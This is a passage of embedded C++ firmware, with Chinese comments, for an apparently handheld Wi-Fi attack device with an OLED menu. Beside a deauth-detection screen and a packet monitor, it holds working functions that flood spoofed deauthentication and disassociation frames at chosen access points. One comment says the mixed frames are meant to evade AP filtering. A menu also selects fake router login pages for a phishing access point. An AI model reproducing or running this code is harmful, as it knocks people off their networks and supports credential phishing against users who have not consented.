            u8g2_for_adafruit_gfx.setCursor(2 - startX, 28); u8g2_for_adafruit_gfx.print(label);
            // 在尾部追加一段空格+文本以形成循环滚动
            u8g2_for_adafruit_gfx.setCursor(2 - startX + textW + 16, 28); u8g2_for_adafruit_gfx.print(label);
          }
          // Deauth/Disassoc 左对齐 y=44/60
          String s2 = String("Deauth: ") + String(g_suspects[idx].deauthCount);
          String s3 = String("Disassoc: ") + String(g_suspects[idx].disassocCount);
          u8g2_for_adafruit_gfx.setCursor(2, 44); u8g2_for_adafruit_gfx.print(s2);
          u8g2_for_adafruit_gfx.setCursor(2, 60); u8g2_for_adafruit_gfx.print(s3);
        } else {
          const char* empt = "暂无记录"; int we=u8g2_for_adafruit_gfx.getUTF8Width(empt); int xe=(display.width()-we)/2; if(xe<0) xe=0;
          u8g2_for_adafruit_gfx.setCursor(xe, 36); u8g2_for_adafruit_gfx.print(empt);
        }
      } else {
        // 统计页（同样采用 y=12,28,44,60）
        const char* backUp = "↑ 返回 ↑"; int wb=u8g2_for_adafruit_gfx.getUTF8Width(backUp); int xb=(display.width()-wb)/2; if(xb<0) xb=0;
        u8g2_for_adafruit_gfx.setCursor(xb, 12); u8g2_for_adafruit_gfx.print(backUp);
        String s2 = String("Deauth: ") + String(g_totalDeauth);
        String s3 = String("Disassoc: ") + String(g_totalDisassoc);
        String s4 = String("总计: ") + String(g_totalDeauth + g_totalDisassoc);
        int w2=u8g2_for_adafruit_gfx.getUTF8Width(s2.c_str()); int x2=(display.width()-w2)/2; if(x2<0)x2=0;
        int w3=u8g2_for_adafruit_gfx.getUTF8Width(s3.c_str()); int x3s=(display.width()-w3)/2; if(x3s<0)x3s=0;
        int w4=u8g2_for_adafruit_gfx.getUTF8Width(s4.c_str()); int x4s=(display.width()-w4)/2; if(x4s<0)x4s=0;
        u8g2_for_adafruit_gfx.setCursor(x2, 28); u8g2_for_adafruit_gfx.print(s2);
        u8g2_for_adafruit_gfx.setCursor(x3s, 44); u8g2_for_adafruit_gfx.print(s3);
        u8g2_for_adafruit_gfx.setCursor(x4s, 60); u8g2_for_adafruit_gfx.print(s4);
      }

      // 取消角落最近事件显示，避免与记录页内容重叠引起换行卡顿

      // 周期性串口调试输出（每1s或计数变化时）
      static unsigned long lastPrintedDeauth = 0, lastPrintedDis = 0;
      if ((g_detectDeauthCount != lastPrintedDeauth) || (g_detectDisassocCount != lastPrintedDis) || (now - g_lastDetectLogMs > 1000)) {
        Serial.print("[Detect] Ch="); Serial.print(curCh);
        Serial.print(" Deauth="); Serial.print((unsigned long)g_totalDeauth);
        Serial.print(" Disassoc="); Serial.print((unsigned long)g_totalDisassoc);
        Serial.print(" cbHits="); Serial.print((unsigned long)g_promiscCbHits);
        Serial.print(" mgmtSeen="); Serial.print((unsigned long)g_mgmtFramesSeen);
        Serial.print(" subtypes[");
        for (int s = 0; s < 16; s++) { if (g_subtypeHistogram[s]) { Serial.print(s); Serial.print(":"); Serial.print(g_subtypeHistogram[s]); Serial.print(" "); } }
        Serial.print("]");
        if (g_lastDetectKind == 0xC0 || g_lastDetectKind == 0xA0) {
          Serial.print(" Last="); Serial.print(g_lastDetectKind == 0xC0 ? "Deauth" : "Disassoc");
          Serial.print(" src=");
          for (int i = 0; i < 6; i++) { Serial.print(g_lastDetectSrc[i], HEX); if (i<5) Serial.print(":"); }
          Serial.print(" reason="); Serial.print(g_lastReason);
        }
        Serial.println();
        lastPrintedDeauth = g_totalDeauth;
        lastPrintedDis = g_totalDisassoc;
        g_lastDetectLogMs = now;
      }

      // 左侧返回指示（仅主页显示）
      // 主页不再显示"返回"文字以避免与标题冲突

      display.display();
    }

    // 键处理
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      if (g_detectUiMode == 0) {
        // 主页：弹出停止确认弹窗
        if (showConfirmModal("停止攻击帧检测")) {
          // 确认停止，完全清理资源并返回
          stopAttackDetection();
          // 清理所有相关变量
          g_suspects.clear();
          g_tempCounts.clear();
          g_totalDeauth = 0;
          g_totalDisassoc = 0;
          g_promiscCbHits = 0;
          g_mgmtFramesSeen = 0;
          for (int i = 0; i < 16; i++) {
            g_subtypeHistogram[i] = 0;
          }
          g_evHead = 0;
          g_evTail = 0;
          g_lastDetectKind = 0;
          g_lastReason = 0;
          detect_border_always_on = false;
          detect_flash_remaining_toggles = 0;
          break;
        }
        // 取消则继续检测
      } else if (g_detectUiMode == 2) { 
        // 统计页：返回主页
        break; 
      } else if (g_detectUiMode == 1) {
        // 记录列表页：返回主页
        if (g_suspects.empty() || g_recordsPage <= 0) {
          // 第一页或无记录：返回主页
          g_detectUiMode = 0;
          g_recordsPage = 0;
        } else {
          // 上一条记录
          g_recordsPage -= 1;
        }
      }
    }
    

    
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      delay(200);
      if (g_detectUiMode == 0) { g_detectUiMode = 1; g_recordsPage = 0; }
      else if (g_detectUiMode == 1) { if (!g_suspects.empty()) g_recordsPage = (g_recordsPage + 1) % (int)g_suspects.size(); }
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      delay(200);
      if (g_detectUiMode == 0) g_detectUiMode = 2;
      else if (g_detectUiMode == 2) g_detectUiMode = 0;
    }
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      delay(200);
      if (g_detectUiMode == 0) {
        // 主页模式：切换到下一个信道组
        switchToNextChannelGroup();
        
        // 显示信道组切换提示弹窗
        showModalMessage("正在监听", getCurrentChannelGroupName());
        
        // 重置驻留时间，让新信道组立即开始工作
        dwellStartMs = millis();
        seenInDwell = false;
        g_tempCounts.clear();
      } else if (g_detectUiMode == 1) {
        g_detectUiMode = 0; // 记录页返回主页
      } else if (g_detectUiMode == 2) {
        g_detectUiMode = 0; // 统计页返回主页
      }
    }
    delay(10);
  }
  stopAttackDetection();
}

// 数据包侦测页面
void drawPacketDetectPage() {
  // 初始化数据包侦测
  g_packetDetectChannel = 1; // 从信道1开始
  startPacketDetection();
  
  const unsigned long drawInterval = 500; // 0.5秒刷新一次
  bool initialPromptShown = false;
  
  while (true) {
    // 在第一次绘制完成后显示初始提示弹窗
    if (!initialPromptShown && g_packetDetectLastDrawMs > 0) {
      showModalMessage("使用上/下键", "切换监听信道");
      initialPromptShown = true;
    }
    
    unsigned long now = millis();
    bool shouldRedraw = false;
    
    // 检查是否需要立即重绘（指示器状态变化）
    static bool lastShowDownIndicator = false;
    static bool lastShowUpIndicator = false;
    static bool lastShowMgmtFrameIndicator = false;
    
    if (g_showDownIndicator != lastShowDownIndicator || 
        g_showUpIndicator != lastShowUpIndicator || 
        g_showMgmtFrameIndicator != lastShowMgmtFrameIndicator) {
      shouldRedraw = true;
      lastShowDownIndicator = g_showDownIndicator;
      lastShowUpIndicator = g_showUpIndicator;
      lastShowMgmtFrameIndicator = g_showMgmtFrameIndicator;
    }
    
    // 每0.5秒更新历史数据和刷新显示，或者指示器状态变化时立即重绘
    if (now - g_packetDetectLastDrawMs >= drawInterval || shouldRedraw) {
      // 只有在正常绘制间隔时才更新历史数据
      if (now - g_packetDetectLastDrawMs >= drawInterval) {
        g_packetDetectLastDrawMs = now;
        
        // 将当前数据包计数添加到历史数据
        g_packetDetectHistory[g_packetDetectHistoryIndex] = g_packetCount;
        g_packetDetectHistoryIndex = (g_packetDetectHistoryIndex + 1) % 64;
        
        // 重置当前信道的数据包计数
        g_packetCount = 0;
      }
      
      // 绘制页面
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      
      // 检查并更新指示器状态
      unsigned long currentTime = millis();
      
      // 检查管理帧指示器是否应该隐藏（基于时间）
      if (g_showMgmtFrameIndicator && (currentTime - g_mgmtFrameIndicatorStartTime >= MGMT_FRAME_INDICATOR_TIME)) {
        g_showMgmtFrameIndicator = false;
      }
      
      // 绘制方向键指示器（顶部左侧）
      if (g_showDownIndicator) {
        u8g2_for_adafruit_gfx.setCursor(2, 10);
        u8g2_for_adafruit_gfx.print("[↓]");
      } else if (g_showUpIndicator) {
        u8g2_for_adafruit_gfx.setCursor(2, 10);
        u8g2_for_adafruit_gfx.print("[↑]");
      }
      
      // 绘制管理帧指示器（顶部右侧）
      if (g_showMgmtFrameIndicator) {
        u8g2_for_adafruit_gfx.setCursor(110, 10);
        u8g2_for_adafruit_gfx.print("[*]");
      }
      
      // 顶部显示当前监测信道和频段（小字体）
      int displayChannel = g_channelPreviewMode ? g_previewChannel : g_packetDetectChannel;
      String channelInfo = String("CH: ") + String(displayChannel);
      if (g_channelPreviewMode) {
        channelInfo += "*";
      }
      channelInfo += " " + getChannelBand(displayChannel);
      // 使用默认字体以支持中文
      int w1 = u8g2_for_adafruit_gfx.getUTF8Width(channelInfo.c_str());
      int x1 = (display.width() - w1) / 2;
      if (x1 < 0) x1 = 0;
      u8g2_for_adafruit_gfx.setCursor(x1, 10);
      u8g2_for_adafruit_gfx.print(channelInfo);
      
      // 绘制统计图表（增加高度以填补删除packets统计后的空间）
      drawPacketChart();
      
      display.display();
    }
    
    // 按键处理
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      if (showConfirmModal("停止数据包监视")) {
        stopPacketDetection();
        break;
      }
    }
    
    // 使用新的按键状态检测函数
    updateKeyStates();
    
    delay(10);
  }
  
  stopPacketDetection();
}

// AP模式网页选择（可扩展）
enum APWebPageKind {
  AP_WEB_TEST = 0,          // 简易认证页（web_test_page.h）
  AP_WEB_ROUTER_AUTH = 1    // 仿路由器认证页（web_router_auth_page.h）
};
int g_apSelectedPage = (int)AP_WEB_ROUTER_AUTH;

bool apWebPageSelectionMenu();

// AP页面选择菜单数据与绘制（参考攻击/首页样式）
static const char* g_apMenuItems[] = {"1.简约现代化", "2.老式路由器"};
static const int AP_MENU_ITEM_COUNT = sizeof(g_apMenuItems) / sizeof(g_apMenuItems[0]);
static int g_apBaseStartIndex = 0; // 供动画基底使用
static int g_apSkipRelIndex = -1;   // 在基础绘制中跳过的相对行（用于避免选中项重复绘制）

// 无刷新基础绘制：AP页面选择菜单
static void drawApMenuBase_NoFlush() {
  display.clearDisplay();
  display.setTextSize(1);
  // 标题：参考频段选择页面样式
  const char* title = "[选择钓鱼页面样式]";
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  {
    int w = u8g2_for_adafruit_gfx.getUTF8Width(title);
    int x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 12);
    u8g2_for_adafruit_gfx.print(title);
  }
  const int BASE_Y = 20; // 与频段选择相同的起始Y
  for (int i = 0; i < AP_MENU_ITEM_COUNT; i++) {
    int menuIndex = i;
    int rectY = BASE_Y + i * HOME_ITEM_HEIGHT;
    int textY = rectY + 12; // 普通项基线
    if (i != g_apSkipRelIndex) {
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(6, textY);
      u8g2_for_adafruit_gfx.print(g_apMenuItems[menuIndex]);
    }
    drawRightChevron(rectY, HOME_RECT_HEIGHT, false);
  }
}
// Web UI攻击状态变量
bool deauthAttackRunning = false;
bool beaconAttackRunning = false;

// LED控制变量
unsigned long lastRedLEDBlink = 0;
const unsigned long RED_LED_BLINK_INTERVAL = 500; // 红灯闪烁间隔（毫秒）
bool redLEDState = false;

// Structure to store target information
struct TargetInfo {
    uint8_t bssid[6];
    int channel;
    bool active;
};

std::vector<TargetInfo> smartTargets;
unsigned long lastScanTime = 0;
const unsigned long SCAN_INTERVAL = 600000; // 10分钟 in milliseconds
// WiFi 扫描完成标志（用于避免固定5秒等待）
volatile bool g_scanDone = false;

// ===== Deauth helpers & constants =====
// 复用的信道分组缓存，避免在循环中频繁创建 std::map
struct ChannelBuckets {
  std::vector<std::vector<const uint8_t *>> buckets;
  struct ExtraBucket {
    int channel;
    std::vector<const uint8_t *> bssids;
  };
  std::vector<ExtraBucket> extras;
  ChannelBuckets() {
    buckets.resize(sizeof(allChannels) / sizeof(allChannels[0]));
  }
  void clearBuckets() {
    for (auto &b : buckets) b.clear();
    for (auto &e : extras) e.bssids.clear();
  }
  int indexForChannel(int ch) const {
    for (size_t i = 0; i < sizeof(allChannels) / sizeof(allChannels[0]); i++) {
      if (allChannels[i] == ch) return (int)i;
    }
    return -1;
  }
  void add(int ch, const uint8_t *bssid) {
    int idx = indexForChannel(ch);
    if (idx >= 0) {
      buckets[(size_t)idx].push_back(bssid);
    } else {
      // 查找或创建额外信道桶
      for (auto &eb : extras) {
        if (eb.channel == ch) {
          eb.bssids.push_back(bssid);
          return;
        }
      }
      ExtraBucket nb;
      nb.channel = ch;
      nb.bssids.push_back(bssid);
      extras.push_back(std::move(nb));
    }
  }
};
static ChannelBuckets channelBucketsCache;
// 广播MAC常量，替代反复的"\xFF..."字面量
const uint8_t BROADCAST_MAC[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
// 默认发送的解除认证原因码序列（与现有逻辑保持一致）
const uint16_t DEAUTH_REASONS[3] = {1, 4, 16};

// 向指定BSSID连续发送一组解除认证帧（按DEAUTH_REASONS顺序），重复burstTimes次
// packetCount用于外部统计计数；interFrameDelayMs用于控制帧间延时，减轻CPU负载与拥塞
inline __attribute__((always_inline)) void sendDeauthBurstToBssid(const uint8_t* bssid,
                                   int burstTimes,
                                   int &packetCount,
                                   int interFrameDelayMs) {
  DeauthFrame frame;
  // 只需一次memcpy即可
  memcpy(&frame.source, bssid, 6);
  memcpy(&frame.access_point, bssid, 6);
  memcpy(&frame.destination, BROADCAST_MAC, 6);
  size_t reasonCount = sizeof(DEAUTH_REASONS) / sizeof(DEAUTH_REASONS[0]);
  if (interFrameDelayMs > 0) {
    for (int burst = 0; burst < burstTimes; burst++) {
      for (size_t r = 0; r < reasonCount; r++) {
        frame.reason = DEAUTH_REASONS[r];
        wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
        packetCount++;
        delay(interFrameDelayMs);
      }
    }
  } else {
    // 无需delay时，去除分支判断，提高效率
    for (int burst = 0; burst < burstTimes; burst++) {
      for (size_t r = 0; r < reasonCount; r++) {
        frame.reason = DEAUTH_REASONS[r];
        wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
        packetCount++;
      }
    }
  }
}

// 根据指定原因码快速连续发送指定数量的解除认证帧
inline __attribute__((always_inline)) void sendFixedReasonDeauthBurst(const uint8_t* bssid,
                                       uint16_t reason,
                                       int framesToSend,
                                       int &packetCount,
                                       int interFrameDelayMs) {
  DeauthFrame frame;
  // 只需一次memcpy即可
  memcpy(&frame.source, bssid, 6);
  memcpy(&frame.access_point, bssid, 6);
  memcpy(&frame.destination, BROADCAST_MAC, 6);
  frame.reason = reason;
  if (interFrameDelayMs > 0) {
    for (int i = 0; i < framesToSend; i++) {
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
      delay(interFrameDelayMs);
    }
  } else {
    for (int i = 0; i < framesToSend; i++) {
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
    }
  }
}

// 根据指定原因码快速连续发送指定数量的解除认证帧（微秒级帧间隔）
inline __attribute__((always_inline)) void sendFixedReasonDeauthBurstUs(const uint8_t* bssid,
                                        uint16_t reason,
                                        int framesToSend,
                                        int &packetCount,
                                        unsigned int interFrameDelayUs) {
  DeauthFrame frame;
  memcpy(&frame.source, bssid, 6);
  memcpy(&frame.access_point, bssid, 6);
  memcpy(&frame.destination, BROADCAST_MAC, 6);
  frame.reason = reason;
  if (interFrameDelayUs > 0) {
    for (int i = 0; i < framesToSend; i++) {
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
      delayMicroseconds(interFrameDelayUs);
    }
  } else {
    for (int i = 0; i < framesToSend; i++) {
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
    }
  }
}

// 向指定BSSID按标准原因码序列（DEAUTH_REASONS）进行burst发送（微秒级帧间隔）
inline __attribute__((always_inline)) void sendDeauthBurstToBssidUs(const uint8_t* bssid,
                                     int burstTimes,
                                     int &packetCount,
                                     unsigned int interFrameDelayUs) {
  DeauthFrame frame;
  memcpy(&frame.source, bssid, 6);
  memcpy(&frame.access_point, bssid, 6);
  memcpy(&frame.destination, BROADCAST_MAC, 6);
  size_t reasonCount = sizeof(DEAUTH_REASONS) / sizeof(DEAUTH_REASONS[0]);
  for (int burst = 0; burst < burstTimes; burst++) {
    for (size_t r = 0; r < reasonCount; r++) {
      frame.reason = DEAUTH_REASONS[r];
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
      if (interFrameDelayUs > 0) delayMicroseconds(interFrameDelayUs);
    }
  }
}

// ============ 优化的非阻塞批量发送函数 ============
// 全局增强模式开关
bool g_enhancedDeauthMode = true; // 默认启用增强模式

// 高效批量发送：预构建帧，减少重复memcpy
inline void sendDeauthBatch(const uint8_t* bssid, int batchSize, int &packetCount) {
  static DeauthFrame frames[3]; // 静态缓存3个原因码的帧
  static bool initialized = false;
  static uint8_t lastBssid[6] = {0};
  
  // 检查是否需要重新初始化帧（BSSID变化时）
  if (!initialized || memcmp(lastBssid, bssid, 6) != 0) {
    for (int i = 0; i < 3; i++) {
      memcpy(frames[i].source, bssid, 6);
      memcpy(frames[i].access_point, bssid, 6);
      memcpy(frames[i].destination, BROADCAST_MAC, 6);
      frames[i].reason = DEAUTH_REASONS[i];
    }
    memcpy(lastBssid, bssid, 6);
    initialized = true;
  }
  
  // 无延时连续发送
  for (int batch = 0; batch < batchSize; batch++) {
    for (int i = 0; i < 3; i++) {
      wifi_tx_raw_frame(&frames[i], sizeof(DeauthFrame));
      packetCount++;
    }
  }
}

// 增强版批量发送：双向攻击，更强效果
inline void sendDeauthBatchEnhanced(const uint8_t* bssid, int batchSize, int &packetCount) {
  static DeauthFrame frames[6]; // 增加到6帧：3个原因码 x 2个方向
  static bool initialized = false;
  static uint8_t lastBssid[6] = {0};
  
  // 检查是否需要重新初始化帧（BSSID变化时）
  if (!initialized || memcmp(lastBssid, bssid, 6) != 0) {
    // AP -> Client 方向（原有）
    for (int i = 0; i < 3; i++) {
      memcpy(frames[i].source, bssid, 6);
      memcpy(frames[i].access_point, bssid, 6);
      memcpy(frames[i].destination, BROADCAST_MAC, 6);
      frames[i].reason = DEAUTH_REASONS[i];
    }
    // Client -> AP 方向（增强）
    for (int i = 0; i < 3; i++) {
      memcpy(frames[i+3].source, BROADCAST_MAC, 6);
      memcpy(frames[i+3].access_point, bssid, 6);
      memcpy(frames[i+3].destination, bssid, 6);
      frames[i+3].reason = DEAUTH_REASONS[i];
    }
    memcpy(lastBssid, bssid, 6);
    initialized = true;
  }
  
  // 混合帧(v1.3): 同批交错发送解除关联帧(0xA0), 降低被AP按纯Deauth特征拦截的概率
  static DeauthFrame dframes[6];
  static bool dinitialized = false;
  static uint8_t dLastBssid[6] = {0};
  if (!dinitialized || memcmp(dLastBssid, bssid, 6) != 0) {
    for (int i = 0; i < 3; i++) {
      memcpy(dframes[i].source, bssid, 6);
      memcpy(dframes[i].access_point, bssid, 6);
      memcpy(dframes[i].destination, BROADCAST_MAC, 6);
      dframes[i].frame_control = 0xA0;   // Disassociation
      dframes[i].duration = 0x0000;
      dframes[i].reason = DEAUTH_REASONS[i];
      memcpy(dframes[i+3].source, BROADCAST_MAC, 6);
      memcpy(dframes[i+3].access_point, bssid, 6);
      memcpy(dframes[i+3].destination, bssid, 6);
      dframes[i+3].frame_control = 0xA0;
      dframes[i+3].duration = 0x0000;
      dframes[i+3].reason = DEAUTH_REASONS[i];
    }
    memcpy(dLastBssid, bssid, 6);
    dinitialized = true;
  }
  
  // 增强的发送逻辑：每批次发送多轮(Deauth + Disassoc 混合)
  for (int batch = 0; batch < batchSize; batch++) {
    // 双向发送，增加成功率
    for (int i = 0; i < 6; i++) {
      wifi_tx_raw_frame(&frames[i], sizeof(DeauthFrame));
      packetCount++;
    }
    // 双向解除关联帧(混合帧,v1.3)
    for (int i = 0; i < 6; i++) {
      wifi_tx_raw_frame(&dframes[i], sizeof(DeauthFrame));
      packetCount++;
    }
  }
}

// 针对顽固目标的增强版本
inline void sendDeauthBurstIntensive(const uint8_t* bssid, int burstCount, int &packetCount) {
  DeauthFrame frame;
  const uint16_t intensiveReasons[] = {1, 2, 3, 4, 5, 6, 7, 8, 15, 16}; // 10个原因码
  
  for (int burst = 0; burst < burstCount; burst++) {
    // AP -> Broadcast
    for (int r = 0; r < 10; r++) {
      memcpy(frame.source, bssid, 6);
      memcpy(frame.access_point, bssid, 6);
      memcpy(frame.destination, BROADCAST_MAC, 6);
      frame.reason = intensiveReasons[r];
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
    }
    // Broadcast -> AP
    for (int r = 0; r < 10; r++) {
      memcpy(frame.source, BROADCAST_MAC, 6);
      memcpy(frame.access_point, bssid, 6);
      memcpy(frame.destination, bssid, 6);
      frame.reason = intensiveReasons[r];
      wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
      packetCount++;
    }
  }
}

// 优化的信道设置函数（避免重复设置）
inline void setChannelOptimized(int channel) {
  if (!g_deauthState.channelSet || g_deauthState.lastChannel != channel) {
    wext_set_channel(WLAN0_NAME, channel);
    g_deauthState.lastChannel = channel;
    g_deauthState.channelSet = true;
  }
}

// 统一的攻击停止函数
void stopAttack() {
  g_deauthState.running = false;
  g_deauthState.mode = ATTACK_IDLE;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 关闭LED
  digitalWrite(LED_R, LOW);
  digitalWrite(LED_G, LOW);
  digitalWrite(LED_B, LOW);
  
  Serial.println("=== 攻击已停止 ===");
}

// timing variables
unsigned long lastDownTime = 0;
unsigned long lastUpTime = 0;
unsigned long lastOkTime = 0;
const unsigned long DEBOUNCE_DELAY = 150;

// ===== BLE蓝牙模块（仅全能版编译） =====
#if ENABLE_BLE
#include "BLEModule.h"
#endif

// IMAGES
static const unsigned char PROGMEM image_wifi_not_connected__copy__bits[] = { 0x21, 0xf0, 0x00, 0x16, 0x0c, 0x00, 0x08, 0x03, 0x00, 0x25, 0xf0, 0x80, 0x42, 0x0c, 0x40, 0x89, 0x02, 0x20, 0x10, 0xa1, 0x00, 0x23, 0x58, 0x80, 0x04, 0x24, 0x00, 0x08, 0x52, 0x00, 0x01, 0xa8, 0x00, 0x02, 0x04, 0x00, 0x00, 0x42, 0x00, 0x00, 0xa1, 0x00, 0x00, 0x40, 0x80, 0x00, 0x00, 0x00 };

rtw_result_t scanResultHandler(rtw_scan_handler_result_t *scan_result) {
  rtw_scan_result_t *record;
  if (scan_result->scan_complete == 0) {
    record = &scan_result->ap_details;
    record->SSID.val[record->SSID.len] = 0;
    WiFiScanResult result;
    result.ssid = String((const char *)record->SSID.val);
    result.channel = record->channel;
    result.rssi = record->signal_strength;
    result.security_type = record->security;  // 添加这行记录加密类型
    memcpy(&result.bssid, &record->BSSID, 6);
    char bssid_str[] = "XX:XX:XX:XX:XX:XX";
    snprintf(bssid_str, sizeof(bssid_str), "%02X:%02X:%02X:%02X:%02X:%02X", result.bssid[0], result.bssid[1], result.bssid[2], result.bssid[3], result.bssid[4], result.bssid[5]);
    result.bssid_str = bssid_str;
    scan_results.push_back(result);
  } else {
    // 扫描完成
    g_scanDone = true;
  }
  return RTW_SUCCESS;
}
// 移除未使用的 selectedmenu()

int scanNetworks() {
  DEBUG_SER_PRINT("Scanning WiFi Networks...");
#if ENABLE_BLE
  checkBleResourcesForWiFi(); // 若BLE资源未释放，先清理，避免与WiFi冲突
#endif
  scan_results.clear();
  SelectedVector.clear(); // 清空选中的WiFi列表
  g_scanDone = false;
  unsigned long startMs = millis();
  if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
    const unsigned long SCAN_TIMEOUT_MS = 2500; // 最长等待2.5秒
    while (!g_scanDone && (millis() - startMs) < SCAN_TIMEOUT_MS) {
      delay(10);
    }
    DEBUG_SER_PRINT(" Done!\n");
    // 重置选择标记，与新的扫描结果对齐
    selectedFlags.assign(scan_results.size(), 0);
    return 0;
  } else {
    DEBUG_SER_PRINT(" Failed!\n");
    return 1;
  }
}

// 复用的扫描流程与UI显示：标题居中+动态显示最新SSID
static void performScanWithUI(const char* title, unsigned long timeoutMs, int maxResults) {
  while (true) {
    display.clearDisplay();
    display.setTextColor(SSD1306_WHITE);
    display.setTextSize(1);

    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    int titleW = u8g2_for_adafruit_gfx.getUTF8Width(title);
    int titleX = (display.width() - titleW) / 2;
    u8g2_for_adafruit_gfx.setCursor(titleX, 24);
    u8g2_for_adafruit_gfx.print(title);
    display.display();

    scan_results.clear();
    SelectedVector.clear();
    g_scanDone = false;
    unsigned long startMs = millis();
    // 扫描等待动画：在中部显示"_-_-_-_-_"与"-_-_-_-_-"交替动画
    const char* frames[2] = {"_-_-_-_-_", "-_-_-_-_-"};
    int frameIndex = 0;
    const unsigned long animIntervalMs = 200;
    unsigned long lastAnimMs = 0;
    if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
      while (!g_scanDone && (millis() - startMs) < timeoutMs) {
        unsigned long nowMs = millis();
        if (nowMs - lastAnimMs >= animIntervalMs) {
          lastAnimMs = nowMs;
          display.clearDisplay();
          u8g2_for_adafruit_gfx.setFontMode(1);
          u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
          int tW = u8g2_for_adafruit_gfx.getUTF8Width(title);
          int tX = (display.width() - tW) / 2;
          u8g2_for_adafruit_gfx.setCursor(tX, 24);
          u8g2_for_adafruit_gfx.print(title);
          const char* animText = frames[frameIndex & 1];
          int aW = u8g2_for_adafruit_gfx.getUTF8Width(animText);
          int aX = (display.width() - aW) / 2;
          if (aX < 0) aX = 0;
          u8g2_for_adafruit_gfx.setCursor(aX, 48);
          u8g2_for_adafruit_gfx.print(animText);
          display.display();
          frameIndex++;
        }
        delay(10);
      }
      if (maxResults > 0 && scan_results.size() > (size_t)maxResults) {
        scan_results.resize(maxResults);
      }
      selectedFlags.assign(scan_results.size(), 0);
    } else {
      Serial.println("扫描启动失败，进入等待状态");
      while (true) delay(1000);
    }

    Serial.println("扫描完成");
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, 25);
    u8g2_for_adafruit_gfx.print("完成");
    display.display();
    delay(300);
    menustate = 0;
    homeState = 0;
    homeStartIndex = 0;
    // g_homeBaseStartIndex 将在首页绘制时同步，无需在此重置
    break;
  }
}

// 移除未使用的 contains()/addValue()
//uint8_t becaon_bssid[6];
inline bool isIndexSelected(int index) {
  return index >= 0 && (size_t)index < selectedFlags.size() && selectedFlags[(size_t)index] != 0;
}

void toggleSelection(int index) {
  bool found = false;
  int foundIndex = -1;
  
  // 查找是否已经选中
  for(size_t i = 0; i < SelectedVector.size(); i++) {
    if(SelectedVector[i] == index) {
      found = true;
      foundIndex = i;
      break;
    }
  }
  
  // 切换选中状态
  if(found) {
    // 删除选中项
    SelectedVector.erase(SelectedVector.begin() + foundIndex);
    if ((size_t)index < selectedFlags.size()) selectedFlags[(size_t)index] = 0;
  } else {
    // 添加新选中项
    SelectedVector.push_back(index);
    if (selectedFlags.size() != scan_results.size()) selectedFlags.assign(scan_results.size(), 0);
    if ((size_t)index < selectedFlags.size()) selectedFlags[(size_t)index] = 1;
  }
}

// 检测字符串是否包含中文字符
bool containsChinese(const String& str) {
  for (size_t i = 0; i < (size_t)str.length(); i++) {
    if ((unsigned char)str[i] > 0x7F) {
      return true;
    }
  }
  return false;
}

String utf8TruncateToWidth(const String& input, int maxPixelWidth) {
  String out = input;
  if (u8g2_for_adafruit_gfx.getUTF8Width(out.c_str()) <= maxPixelWidth) return out;
  int ellipsisWidth = u8g2_for_adafruit_gfx.getUTF8Width("...");
  // Trim until text + ellipsis fits
  while (out.length() > 0 && (u8g2_for_adafruit_gfx.getUTF8Width(out.c_str()) + ellipsisWidth) > maxPixelWidth) {
    out.remove(out.length() - 1);
    // ensure we don't cut in the middle of a UTF-8 multibyte char
    while (out.length() > 0) {
      uint8_t last = (uint8_t)out[out.length() - 1];
      if ((last & 0xC0) == 0x80) {
        out.remove(out.length() - 1);
      } else {
        break;
      }
    }
  }
  if (out.length() == 0) return String("...");
  return out + "...";
}

// ============ WPA3/PMF 防护识别 ============
// 7x7 盾牌图标（MSB优先、逐行字节），用于在SSID列表标记带防护的网络
static const unsigned char PROGMEM g_shieldIcon7x7[] = {
  0xFE, 0xFE, 0x7C, 0x7C, 0x38, 0x38, 0x10
};

// 是否为WPA3/SAE网络（强制PMF管理帧保护，解除认证攻击无效）
bool isWpa3Security(rtw_security_t sec) {
  return (sec == RTW_SECURITY_WPA3_AES_PSK) || (sec == RTW_SECURITY_WPA2_WPA3_MIXED);
}

// 是否启用管理帧保护（PMF）：WPA3强制；WPA2+CMAC(BIP)为PMF必选
bool isPmfProtected(rtw_security_t sec) {
  return isWpa3Security(sec) || (sec == RTW_SECURITY_WPA2_AES_CMAC);
}

// 加密类型中文名（用于详情页与Web UI）
String getSecurityName(rtw_security_t sec) {
  switch (sec) {
    case RTW_SECURITY_OPEN:                 return "开放(无密码)";
    case RTW_SECURITY_WEP_PSK:
    case RTW_SECURITY_WEP_SHARED:           return "WEP(已淘汰)";
    case RTW_SECURITY_WPA_AES_PSK:
    case RTW_SECURITY_WPA_TKIP_PSK:
